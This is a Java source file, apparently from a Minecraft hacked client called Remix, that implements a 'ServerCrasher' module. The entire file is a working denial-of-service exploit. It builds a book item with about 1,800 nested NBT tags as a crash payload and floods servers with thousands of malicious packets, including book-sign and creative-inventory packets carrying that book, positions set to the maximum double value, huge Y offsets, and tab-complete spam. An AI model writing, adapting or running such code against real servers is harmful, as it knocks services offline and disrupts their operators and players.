package me.remix.module.misc;

import io.netty.buffer.Unpooled;
import java.util.concurrent.ThreadLocalRandom;
import me.remix.command.CommandManager;
import me.remix.event.EventHandler;
import me.remix.event.holder.EmptyPacketHolder;
import me.remix.module.ClientModuleCategory;
import me.remix.module.ToggleableModule;
import me.remix.network.protocol.AuxSwitchMaps;
import me.remix.setting.Setting;
import me.remix.ui.clickgui.CategoryPanelState;
import me.remix.util.enums.PacketEventType;
import net.minecraft.init.Items;
import net.minecraft.item.ItemStack;
import net.minecraft.nbt.NBTTagCompound;
import net.minecraft.nbt.NBTTagList;
import net.minecraft.nbt.NBTTagString;
import net.minecraft.network.PacketBuffer;
import net.minecraft.network.play.client.C07PacketPlayerDigging;
import net.minecraft.network.play.client.C08PacketPlayerBlockPlacement;
import net.minecraft.network.play.client.C09PacketHeldItemChange;
import net.minecraft.network.play.client.C0EPacketClickWindow;
import net.minecraft.network.play.client.C10PacketCreativeInventoryAction;
import net.minecraft.network.play.client.C14PacketTabComplete;
import net.minecraft.network.play.client.C17PacketCustomPayload;
import net.minecraft.network.play.client.C03PacketPlayer.C04PacketPlayerPosition;
import net.minecraft.network.play.client.C03PacketPlayer.C06PacketPlayerPosLook;
import net.minecraft.network.play.client.C07PacketPlayerDigging.Action;
import net.minecraft.util.BlockPos;
import net.minecraft.util.EnumFacing;
import xyz.vladymyr.velix.event.PositionPhasedEventListener;

public final class ServerCrasher extends ToggleableModule {
   private final PacketBuffer payloadBuffer;
   private double offsetX;
   private double offsetZ;
   private final Setting<me.remix.util.enums.DisablerMode> modeSetting = new Setting<>("Mode", this, me.remix.util.enums.DisablerMode.FLY);
   private final Setting delaySetting;
   private double lastY;
   private final Setting amountSetting = new Setting("Amount", this, 1000.0, 0.0, 10000.0, 100.0);
   private ItemStack crashBookStack;

   private void sendTabCompletePackets(int integer) {
      PacketEventType.getEventId();
      C14PacketTabComplete var3 = new C14PacketTabComplete("/");

      for (int var4 = 0; var4 < integer; var4++) {
         this.onKeyInput(var3);
      }
   }

   private void sendPositionSpoofPackets(int integer) {
      PacketEventType.getDefaultEventId();

      for (int var3 = 0; var3 < integer; var3++) {
         this.offsetZ += 5.0;
         this.onKeyInput(
            new C06PacketPlayerPosLook(
               this.offsetX,
               this.lastY,
               this.offsetZ,
               minecraft.thePlayer.rotationYaw + ThreadLocalRandom.current().nextFloat(),
               minecraft.thePlayer.rotationPitch,
               false
            )
         );
         this.offsetX += 5.0;
         this.onKeyInput(
            new C06PacketPlayerPosLook(this.offsetX, this.lastY, this.offsetZ, minecraft.thePlayer.rotationYaw, minecraft.thePlayer.rotationPitch, false)
         );
      }

      minecraft.thePlayer.setPositionAndUpdate(this.offsetX, this.lastY, this.offsetZ);
   }

   public ServerCrasher() {
      super("ServerCrasher", CategoryPanelState.create(ClientModuleCategory.MOVEMENT));
      PacketEventType.getEventId();
      this.delaySetting = new Setting("Delay", this, 200.0, 0.0, 5000.0, 100.0);
      this.payloadBuffer = new PacketBuffer(Unpooled.buffer());
      this.setDisplayName("Server Crasher");
      this.buildCrashBook();
   }

   @EventHandler(mc = PositionPhasedEventListener.class)
   public void onPreMotion(PositionPhasedEventListener hz) {
      if (this.modeSetting.getModeValue() == me.remix.util.enums.DisablerMode.PLACE) {
         hz.setEnabled(true);
      }
   }

   @Override
   public void initializeModule() {
      if (minecraft.thePlayer != null) {
         this.offsetX = minecraft.thePlayer.posX;
         this.lastY = minecraft.thePlayer.posY;
         this.offsetZ = minecraft.thePlayer.posZ;
      }

      super.initializeModule();
   }

   private void sendBookPayloadPackets(int integer) {
      PacketEventType.getDefaultEventId();
      C17PacketCustomPayload var3 = new C17PacketCustomPayload("MC|BSign", this.payloadBuffer);

      for (int var4 = 0; var4 < integer; var4++) {
         this.onKeyInput(var3);
      }
   }

   private void sendExtremePositionPackets(int integer) {
      C04PacketPlayerPosition var3 = new C04PacketPlayerPosition(1.7976931348623157E308, 1.7976931348623157E308, 1.7976931348623157E308, true);
      PacketEventType.getDefaultEventId();
      C04PacketPlayerPosition var4 = new C04PacketPlayerPosition(-1.7976931348623157E308, -1.7976931348623157E308, -1.7976931348623157E308, true);

      for (int var5 = 0; var5 < integer; var5++) {
         this.onKeyInput(var5 % 2 == 0 ? var3 : var4);
      }
   }

   private void sendHugeYPackets(int integer) {
      C06PacketPlayerPosLook var3 = new C06PacketPlayerPosLook(
         minecraft.thePlayer.posX,
         minecraft.thePlayer.posY + 2.147483647E9,
         minecraft.thePlayer.posZ,
         minecraft.thePlayer.rotationYaw,
         minecraft.thePlayer.rotationPitch,
         true
      );
      PacketEventType.getDefaultEventId();

      for (int var4 = 0; var4 < integer; var4++) {
         this.onKeyInput(var3);
      }
   }

   private void buildCrashBook() {
      String var2 = "Owned by Remix ";
      NBTTagCompound var3 = new NBTTagCompound();
      NBTTagList var4 = new NBTTagList();
      StringBuilder var5 = new StringBuilder();
      PacketEventType.getEventId();
      short var6 = 1800;

      for (int var7 = 0; var7 < 1800; var7++) {
         var5.append("{extra:[");
      }

      var5.append("{");

      for (int var9 = 0; var9 < 1801; var9++) {
         char var8 = "Owned by Remix ".charAt(var9 % "Owned by Remix ".length());
         var5.append("text:").append(var8).append("}],");
      }

      String var10 = var5.substring(0, var5.length() - 2);
      var4.appendTag(new NBTTagString(var10));
      var3.setString("author", "jesus");
      var3.setString("title", "onetap book");
      var3.setTag("pages", var4);
      ItemStack var11 = new ItemStack(Items.writable_book, 64);
      var11.setTagCompound(var3);
      this.payloadBuffer.writeItemStackToBuffer(var11);
      this.crashBookStack = var11;
   }

   private void sendCreativeBookPackets(int integer) {
      C10PacketCreativeInventoryAction var3 = new C10PacketCreativeInventoryAction(36, this.crashBookStack);
      PacketEventType.getEventId();

      for (int var4 = 0; var4 < integer; var4++) {
         this.onKeyInput(var3);
      }
   }

   private void sendBookPlacementPackets(int integer) {
      PacketEventType.getEventId();
      C08PacketPlayerBlockPlacement var3 = new C08PacketPlayerBlockPlacement(this.crashBookStack);

      for (int var4 = 0; var4 < integer; var4++) {
         this.onKeyInput(var3);
      }
   }

   private void sendWindowClickPackets(int integer) {
      PacketEventType.getDefaultEventId();
      C0EPacketClickWindow var3 = new C0EPacketClickWindow(0, 255, 0, 1, this.crashBookStack, (short)0);

      for (int var4 = 0; var4 < integer; var4++) {
         this.onKeyInput(var3);
      }
   }

   @Override
   public String getSuffix() {
      return this.modeSetting.getModeValue().getDisplayName();
   }

   @EventHandler(mc = EmptyPacketHolder.class)
   public void onPacketSend(EmptyPacketHolder in) {
      if (minecraft.theWorld != null) {
         if (this.stopwatch.hasElapsedAndReset((long)this.delaySetting.getNumberValue())) {
            int var3 = (int)this.amountSetting.getNumberValue();
            switch (AuxSwitchMaps.DISABLER_MODE_ORDINALS[this.modeSetting.getModeValue().ordinal()]) {
               case 1:
                  this.sendBookPayloadPackets(var3);
                  break;
               case 2:
                  this.sendBookPlacementPackets(var3);
                  break;
               case 3:
                  this.sendPositionSpoofPackets(var3);
                  this.toggle();
                  break;
               case 4:
                  this.sendHugeYPackets(var3);
                  break;
               case 5:
                  this.sendWindowClickPackets(var3);
                  break;
               case 6:
                  this.sendTabCompletePackets(var3);
                  break;
               case 7:
                  this.sendExtremePositionPackets(var3 * 10);
                  break;
               case 8:
                  for (int var4 = 0; var4 < var3; var4++) {
                     int var5 = var4 % 9;
                     this.onKeyInput(new C09PacketHeldItemChange(var5));
                     this.onKeyInput(new C08PacketPlayerBlockPlacement(minecraft.thePlayer.inventory.getStackInSlot(var5)));
                     this.onKeyInput(new C07PacketPlayerDigging(Action.RELEASE_USE_ITEM, BlockPos.ORIGIN, EnumFacing.DOWN));
                  }
                  break;
               case 9:
                  this.sendCreativeBookPackets(var3);
            }

            CommandManager.logError("Attempting to Crash the Server!");
         }
      } else {
         minecraft.timer.timerSpeed = 1.0F;
         this.toggle();
      }
   }
}
